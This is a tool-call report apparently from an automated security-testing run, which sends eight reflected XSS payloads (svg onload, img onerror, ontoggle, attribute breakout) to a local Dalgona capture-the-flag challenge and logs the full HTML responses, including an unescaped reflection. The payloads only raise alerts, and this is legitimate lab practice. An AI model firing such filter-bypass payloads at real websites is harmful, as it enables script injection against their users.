# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Identifier**: batch_xss_bypass_probe
- **Call ID**: 3ENy0kw1lpjgW8XhXNJwwO8nBp4

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32809
concurrent: 5
delay-seconds: 0
https: auto
keyword: onload
max-body-size: 4096
method: GET
paths: |-
    /page?name=<svg/onload=alert(String.fromCharCode(88,83,83))>
    /page?name=<svg/onload=alert(/XSS/)>
    /page?name=<svg/onload=alert(window.atob(%22WFNT%22))>
    /page?name=<img/src=x onerror=alert(String.fromCharCode(88,83,83))>
    /page?name=<body onload=alert(String.fromCharCode(88,83,83))>
    /page?name=<details open ontoggle=alert(String.fromCharCode(88,83,83))>
    /page?name=<marquee onstart=alert(String.fromCharCode(88,83,83))>
    /page?name="><svg/onload=alert(String.fromCharCode(88,83,83))>
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 8
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [4/8] /page?name=<img/src=x onerror=alert(String.fromCharCode(88,83,83))> -> Status: 0, Size: 0 bytes
[info] [5/8] /page?name=<body onload=alert(String.fromCharCode(88,83,83))> -> Status: 0, Size: 0 bytes
[info] [6/8] /page?name=<details open ontoggle=alert(String.fromCharCode(88,83,83))> -> Status: 0, Size: 0 bytes
[info] [7/8] /page?name=<marquee onstart=alert(String.fromCharCode(88,83,83))> -> Status: 0, Size: 0 bytes
[info] [1/8] /page?name=<svg/onload=alert(String.fromCharCode(88,83,83))> -> Status: 200, Size: 949 bytes
[info] [2/8] /page?name=<svg/onload=alert(/XSS/)> -> Status: 200, Size: 925 bytes
[info] [3/8] /page?name=<svg/onload=alert(window.atob(%22WFNT%22))> -> Status: 200, Size: 939 bytes
[info] [8/8] /page?name="><svg/onload=alert(String.fromCharCode(88,83,83))> -> Status: 200, Size: 951 bytes
[info] === Batch Request Summary ===
[info] Total: 8, Success: 8, Filtered: 0, Errors: 0
[info] Request #5: Found keyword 'onload' in response
[info] Request #1: Found keyword 'onload' in response
[info] Request #2: Found keyword 'onload' in response
[info] Request #3: Found keyword 'onload' in response
[info] Request #8: Found keyword 'onload' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1820375847.txt
[info] === Batch HTTP Request Results ===
Total Requests: 8
Successful: 8
Filtered: 0
Errors: 0

--- Request #4 ---
Path: /page?name=<img/src=x onerror=alert(String.fromCharCode(88,83,83))>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;img/src=x onerror=alert(String.fromCharCode(88,83,83))&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #5 ---
Path: /page?name=<body onload=alert(String.fromCharCode(88,83,83))>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;body onload=alert(String.fromCharCode(88,83,83))&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [onload]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name=&lt;body onload=alert(String.fromCharCode(88,83,83))&gt; HTTP/1.1').
                                                                 ^~~~~~~                                                    
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #6 ---
Path: /page?name=<details open ontoggle=alert(String.fromCharCode(88,83,83))>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;details open ontoggle=alert(String.fromCharCode(88,83,83))&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #7 ---
Path: /page?name=<marquee onstart=alert(String.fromCharCode(88,83,83))>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;marquee onstart=alert(String.fromCharCode(88,83,83))&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #1 ---
Path: /page?name=<svg/onload=alert(String.fromCharCode(88,83,83))>
Status: 200
Size: 949 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:38:21 GMT
Content-Length: 949


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<svg/onload=alert(String.fromCharCode(88,83,83))>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [onload]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="<svg/onload=alert(String.fromCharCode(88,83,83))>">
                                                                                                    ^~~~~~~                                      
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #2 ---
Path: /page?name=<svg/onload=alert(/XSS/)>
Status: 200
Size: 925 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:38:21 GMT
Content-Length: 925


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<svg/onload=alert(/XSS/)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [onload]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="<svg/onload=alert(/XSS/)>">
                                                                                                    ^~~~~~~              
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #3 ---
Path: /page?name=<svg/onload=alert(window.atob(%22WFNT%22))>
Status: 200
Size: 939 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:38:21 GMT
Content-Length: 939


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="<svg/onload=alert(window.atob("WFNT"))>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [onload]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value="<svg/onload=alert(window.atob("WFNT"))>">
                                                                                                    ^~~~~~~                            
  24 |                 </form>
  25 |             </div>
  26 |         </div>


--- Request #8 ---
Path: /page?name="><svg/onload=alert(String.fromCharCode(88,83,83))>
Status: 200
Size: 951 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:38:21 GMT
Content-Length: 951


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value=""><svg/onload=alert(String.fromCharCode(88,83,83))>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [onload]:
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 >                     <input type=text name=name placeholder="Enter your name..." value=""><svg/onload=alert(String.fromCharCode(88,83,83))>">
                                                                                                      ^~~~~~~                                      
  24 |                 </form>
  25 |             </div>
  26 |         </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 4      /page?name=<img/src=x onerror=alert(String.fr...   0        0         
[info] 5      /page?name=<body onload=alert(String.fromChar...   0        0         
[info] 6      /page?name=<details open ontoggle=alert(Strin...   0        0         
[info] 7      /page?name=<marquee onstart=alert(String.from...   0        0         
[info] 1      /page?name=<svg/onload=alert(String.fromCharC...   200      949       
[info] 2      /page?name=<svg/onload=alert(/XSS/)>               200      925       
[info] 3      /page?name=<svg/onload=alert(window.atob(%22W...   200      939       
[info] 8      /page?name="><svg/onload=alert(String.fromCha...   200      951       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
